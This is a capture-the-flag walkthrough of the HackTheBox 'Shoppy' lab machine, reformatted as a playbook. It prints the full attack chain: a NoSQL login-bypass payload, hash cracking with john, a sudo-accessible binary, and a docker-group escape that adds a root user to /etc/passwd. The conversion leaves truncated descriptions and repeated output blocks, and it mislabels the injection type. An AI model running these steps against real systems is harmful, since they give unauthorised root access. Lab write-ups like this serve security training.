# Shoppy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1D9D527A678C7C03`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Shoppy/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Shoppy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Shoppy machine, you'll learn: NoSQL injection, docker escape! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this HackTheBox Shoppy machine, you'll learn: NoSQL injection, docker escape! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Shoppy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 9093
- HTTP on Port 80
- Initial Foothold

## Tools

nmap, gobuster, ffuf, dirb, wget, python, strings, file, john, openssl, ghidra, docker

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan and nmap result, we have 3 ports are opened: Ports Open | Service 22 | OpenSSH 8.4p1 Debian 80 | nginx 1.23.1 9093 | HTTP??

**Expected:** ┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# export RHOSTS={target_ip} 
                                                                                                           
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE  REASON         VERSION
22/tcp   open  ssh      syn-ack ttl 63 OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 9e5e8351d99f89ea471a12eb81f922c0 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDApZi3Kltv1yDHTatw6pKZfuIcoHfTnVe0W1yc9Uw7NMUinxjjQaQ731J+eCTwd8hBcZT6HQwcchDNR50Lwyp2a/KpXuH2my+2/tDvISTRTgwfMy1sDrG3+KPEzBag07m7ycshp8KhrRq0faHPrEgcagkb5T8mnT6zr3YonzoMyIpT+Q1O0JAre6GPgJc9im/tjaqhwUxCH5MxJCKQxaUf2SlGjRCH5/xEkNO20BEUYokjoAWwHUWjK2mlIrBQfd4/lcUzMnc5WT9pVBqQBw+/7LbFRyH4TLmGT9PPEr8D8iygWYpuG7WFOZlU8oOhO0+uBqZFgJFFOevq+42q42BvYYR/z+mFox+Q2lz7viSCV7nBMdcWto6USWLrx1AkVXNGeuRjr3l0r/698sQjDy5v0GnU9cMHeYkMc+TuiIaJJ5oRrS

### analysis: HTTP on Port 9093

In the above nmap's http-title, it says Did not follow redirect to http://shoppy.htb, let's add that domain to /etc/hosts: Home page: Hmm... Let's google those outputs. After some goolging, I found that this is the Promscale, which is a unified metric and trace observability backend for Prometheus, Jaeger and OpenTelemetry built on PostgreSQL and TimescaleDB. Promscale GitHub repository: https://github.com/timescale/promscale Also, in their GitHub repository, Promscale exposes Prometheus metrics

**Expected:** ┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# echo "$RHOSTS shoppy.htb" | tee -a /etc/hosts

### analysis: HTTP on Port 80

Home page: Since this host has a domain in HTTP, we can fuzz the subdomain via ffuf: Let's add that subdomain to /etc/hosts! I tried to do login bypass via SQL injection and guessing the credentials, but no luck. Take a step back again. Let's enumerate hidden directory via gobuster in shoppy.htb! Found directories: admin , /login When I reach to /admin, it redirects me to /login: When I tried to do a login bypass via SQL injection, some weird behavior happened: 504 Gateway Time-out? Now, I suspe

Documented artifact:
admin' || '1==1

**Expected:** ┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/namelist.txt -u http://shoppy.htb/ -H "Host: FUZZ.shoppy.htb" -fs 169 -t 100 
[...]
mattermost              [Status: 200, Size: 3122, Words: 141, Lines: 1, Duration: 192ms]
...
{target_ip} shoppy.htb mattermost.shoppy.htb
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# gobuster dir -u http://shoppy.htb/ -w /usr/share/wordlists/dirb/common.txt -t 100 -r
[...]
/admin                (Status: 200) [Size: 1074]
/Admin                (Status: 200) [Size: 1074]
/ADMIN                (Status: 200) [Size: 1074]
/favicon.ico          (Status: 200) [Size: 213054]
/login                (Status: 200) [Size: 1074]
/Login                (Status: 200) [Size: 1074]

### exploitation: Initial Foothold

In here, I can search users. What if the search query is vulnerable to NoSQL injection? This will returns a True boolean value. It has a Download export button! Found user josh hashed password! Let's crack that! If we copy and paste that hash into hash-identifier, it outputs that it's a MD5 hash! Armed with this information, we can crack this hash via john: Cracked! Since this machine has SSH opened, I'll try to login as josh in SSH: Hmm... Not a correct password for josh in SSH. Ok, let's go ba

Documented artifact:
' || '1==1

**Expected:** ┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# hash-identifier   
[...]
 HASH: {Redacted}

Possible Hashs:
[+] MD5
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5 josh.hash
[...]
{Redacted} (josh)
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# ssh jaeger@$RHOSTS
jaeger@{target_ip}'s password: 
<REDACTED_SECRET>
jaeger@shoppy:~$ whoami;hostname;id;ip a
jaeger
shoppy
uid=1000(jaeger) gid=1000(jaeger) groups=1000(jaeger)
[...]
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:58:78 brd ff:ff:ff:ff:ff:ff
    altname enp3s0
    altname ens160
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:5878/64 scope global dynamic mngtmpaddr 
       valid_lft 86399sec preferred_lft 14399sec
    inet6 fe80::250:56ff:feb9:5878/64 scope link 
       valid_lft forever preferred_lft forever
3: docker0:  mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 02

### exploitation: Initial Foothold (command 2)

In here, I can search users. What if the search query is vulnerable to NoSQL injection? This will returns a True boolean value. It has a Download export button! Found user josh hashed password! Let's crack that! If we copy and paste that hash into hash-identifier, it outputs that it's a MD5 hash! Armed with this information, we can crack this hash via john: Cracked! Since this machine has SSH opened, I'll try to login as josh in SSH: Hmm... Not a correct password for josh in SSH. Ok, let's go ba

Documented artifact:
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# ssh josh@$RHOSTS
josh@{target_ip}'s password: 
<REDACTED_SECRET> denied, please try again.

**Expected:** ┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# hash-identifier   
[...]
 HASH: {Redacted}

Possible Hashs:
[+] MD5
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5 josh.hash
[...]
{Redacted} (josh)
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# ssh jaeger@$RHOSTS
jaeger@{target_ip}'s password: 
<REDACTED_SECRET>
jaeger@shoppy:~$ whoami;hostname;id;ip a
jaeger
shoppy
uid=1000(jaeger) gid=1000(jaeger) groups=1000(jaeger)
[...]
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:58:78 brd ff:ff:ff:ff:ff:ff
    altname enp3s0
    altname ens160
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:5878/64 scope global dynamic mngtmpaddr 
       valid_lft 86399sec preferred_lft 14399sec
    inet6 fe80::250:56ff:feb9:5878/64 scope link 
       valid_lft forever preferred_lft forever
3: docker0:  mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 02

### analysis: jaeger to deploy

Sudo permission: We can run /home/deploy/password-manager as user deploy! Let's take a look at that file: It's a ELF 64-bit LSB executable, and it's owned by user deploy. We can use strings to find all the string inside that executable: When this executable runs, it'll ask our master password. If the master password is correct, than cat the /home/deploy/creds.txt file. However, this creds.txt is owned by deploy, and only has read/write access for the owner. I tried to use all the password that w

Documented artifact:
jaeger@shoppy:~$ file /home/deploy/password-manager
/home/deploy/password-manager: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=400b2ed9d2b4121f9991060f343348080d2905d1, for GNU/Linux 3.2.0, not stripped

jaeger@shoppy:~$ ls -lah /home/deploy/password-manager
-rwxr--r-- 1 deploy deploy 19K Jul 22 13:20 /home/deploy/password-manager

**Expected:** jaeger@shoppy:~$ sudo -l
[sudo] password for jaeger: 
Matching Defaults entries for jaeger on shoppy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jaeger may run the following commands on shoppy:
    (deploy) /home/deploy/password-manager
...
jaeger@shoppy:~$ strings /home/deploy/password-manager
[...]
Welcome to Josh password manager!
Please enter your master password: 
<REDACTED_SECRET> granted! Here is creds !
cat /home/deploy/creds.txt
Access denied! This incident will be reported !
[...]
...
jaeger@shoppy:~$ ls -lah /home/deploy
-rw------- 1 deploy deploy   56 Jul 22 13:15 creds.txt
...
jaeger@shoppy:~$ su deploy
Password: 

$ python3 -c "import pty;pty.spawn('/bin/bash')"
deploy@shoppy:/home/jaeger$ whoami;hostname;id
deploy
shoppy
uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker)

### analysis: jaeger to deploy (command 2)

Sudo permission: We can run /home/deploy/password-manager as user deploy! Let's take a look at that file: It's a ELF 64-bit LSB executable, and it's owned by user deploy. We can use strings to find all the string inside that executable: When this executable runs, it'll ask our master password. If the master password is correct, than cat the /home/deploy/creds.txt file. However, this creds.txt is owned by deploy, and only has read/write access for the owner. I tried to use all the password that w

Documented artifact:
jaeger@shoppy:~$ sudo -u deploy /home/deploy/password-manager
Welcome to Josh password manager!
Please enter your master password: <REDACTED_SECRET>
Access denied! This incident will be reported !

jaeger@shoppy:~$ sudo -u deploy /home/deploy/password-manager
Welcome to Josh password manager!
Please enter your master password: <REDACTED_SECRET>
Access denied! This incident will be reported !

**Expected:** jaeger@shoppy:~$ sudo -l
[sudo] password for jaeger: 
Matching Defaults entries for jaeger on shoppy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jaeger may run the following commands on shoppy:
    (deploy) /home/deploy/password-manager
...
jaeger@shoppy:~$ strings /home/deploy/password-manager
[...]
Welcome to Josh password manager!
Please enter your master password: 
<REDACTED_SECRET> granted! Here is creds !
cat /home/deploy/creds.txt
Access denied! This incident will be reported !
[...]
...
jaeger@shoppy:~$ ls -lah /home/deploy
-rw------- 1 deploy deploy   56 Jul 22 13:15 creds.txt
...
jaeger@shoppy:~$ su deploy
Password: 

$ python3 -c "import pty;pty.spawn('/bin/bash')"
deploy@shoppy:/home/jaeger$ whoami;hostname;id
deploy
shoppy
uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker)

### analysis: jaeger to deploy (command 3)

Sudo permission: We can run /home/deploy/password-manager as user deploy! Let's take a look at that file: It's a ELF 64-bit LSB executable, and it's owned by user deploy. We can use strings to find all the string inside that executable: When this executable runs, it'll ask our master password. If the master password is correct, than cat the /home/deploy/creds.txt file. However, this creds.txt is owned by deploy, and only has read/write access for the owner. I tried to use all the password that w

Documented artifact:
jaeger@shoppy:~$ cd /home/deploy/
jaeger@shoppy:/home/deploy$ python3 -m http.server 1337
Serving HTTP on 0.0.0.0 port 1337 (http://0.0.0.0:1337/) ...

┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# wget http://$RHOSTS:1337/password-manager;chmod +x password-manager

**Expected:** jaeger@shoppy:~$ sudo -l
[sudo] password for jaeger: 
Matching Defaults entries for jaeger on shoppy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jaeger may run the following commands on shoppy:
    (deploy) /home/deploy/password-manager
...
jaeger@shoppy:~$ strings /home/deploy/password-manager
[...]
Welcome to Josh password manager!
Please enter your master password: 
<REDACTED_SECRET> granted! Here is creds !
cat /home/deploy/creds.txt
Access denied! This incident will be reported !
[...]
...
jaeger@shoppy:~$ ls -lah /home/deploy
-rw------- 1 deploy deploy   56 Jul 22 13:15 creds.txt
...
jaeger@shoppy:~$ su deploy
Password: 

$ python3 -c "import pty;pty.spawn('/bin/bash')"
deploy@shoppy:/home/jaeger$ whoami;hostname;id
deploy
shoppy
uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker)

### analysis: deploy to root

In the id output, we can see that the deploy user is inside the docker group! Let's enumerate the docker! It has an alpine image! How about we spin up the alpine image with root privilege, and add a new user to the host? Note: You can read the root flag from here, but you're inside the docker container, it's not the real root. Generate a password for passwd: <REDACTED_SECRET> a new user with root privilege: Switch User to newly created user: I'm root! :D

Documented artifact:
deploy@shoppy:~$ docker run -it -v /:/host/ alpine:latest chroot /host/ bash

root@00ce009acacb:/# ip a
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
48: eth0@if49:  mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever

**Expected:** deploy@shoppy:~$ id
uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker)
...
deploy@shoppy:~$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED        SIZE
alpine       latest    d7d3d98c851f   2 months ago   5.53MB
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# openssl passwd password
$1$vFvyuJKr$hY/SAnQcnw55YvCSyB53n1
...
deploy@shoppy:~$ su pwned
Password:

<REDACTED_SECRET> whoami;hostname;id;ip a
root
shoppy
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:58:78 brd ff:ff:ff:ff:ff:ff
    altname enp3s0
    altname ens160
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:5878/64 scope global dynamic mngtmpaddr 
       valid_lft 86400sec preferred_lft 14400sec
    inet6 fe80::250:56ff:feb9:5878/64 scope link 
       valid_lft forever preferred_lft forever
3: docker0:  mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 02:42:a1:bb:17:d2 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd 172.17

### analysis: deploy to root (command 2)

In the id output, we can see that the deploy user is inside the docker group! Let's enumerate the docker! It has an alpine image! How about we spin up the alpine image with root privilege, and add a new user to the host? Note: You can read the root flag from here, but you're inside the docker container, it's not the real root. Generate a password for passwd: <REDACTED_SECRET> a new user with root privilege: Switch User to newly created user: I'm root! :D

Documented artifact:
root@00ce009acacb:/# echo "pwned:\$1\$vFvyuJKr\$hY/SAnQcnw55YvCSyB53n1:0:0:root:/root:/bin/bash" >> /etc/passwd
root@00ce009acacb:/# exit

**Expected:** deploy@shoppy:~$ id
uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker)
...
deploy@shoppy:~$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED        SIZE
alpine       latest    d7d3d98c851f   2 months ago   5.53MB
...
┌──(root🌸siunam)-[~/ctf/htb/Machines/Shoppy]
└─# openssl passwd password
$1$vFvyuJKr$hY/SAnQcnw55YvCSyB53n1
...
deploy@shoppy:~$ su pwned
Password:

<REDACTED_SECRET> whoami;hostname;id;ip a
root
shoppy
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:58:78 brd ff:ff:ff:ff:ff:ff
    altname enp3s0
    altname ens160
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:5878/64 scope global dynamic mngtmpaddr 
       valid_lft 86400sec preferred_lft 14400sec
    inet6 fe80::250:56ff:feb9:5878/64 scope link 
       valid_lft forever preferred_lft forever
3: docker0:  mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 02:42:a1:bb:17:d2 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd 172.17

### analysis: Rooted

root.txt:

**Expected:** root@shoppy:/home/deploy# cat /root/root.txt 
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Shoppy/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Shoppy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
